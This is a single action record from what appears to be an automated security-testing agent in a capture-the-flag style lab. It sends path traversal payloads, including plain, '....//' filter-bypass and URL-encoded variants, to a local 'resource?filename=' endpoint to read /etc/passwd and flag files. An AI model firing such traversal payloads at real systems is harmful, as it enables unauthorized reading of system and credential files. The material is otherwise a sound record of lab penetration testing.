# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"重发带 fuzztag 渲染的 6 个路径变体","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"flag{","max-requests":6,"url":"http://127.0.0.1:32817/resource?filename={{params(fn)}}","variables":{"fn":["css/bootstrap.min.css","../../../../etc/passwd","....//....//....//....//etc/passwd","%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd","../../../flag","../../../flag.txt"]}},"identifier":"test_resource_variants3"}
```

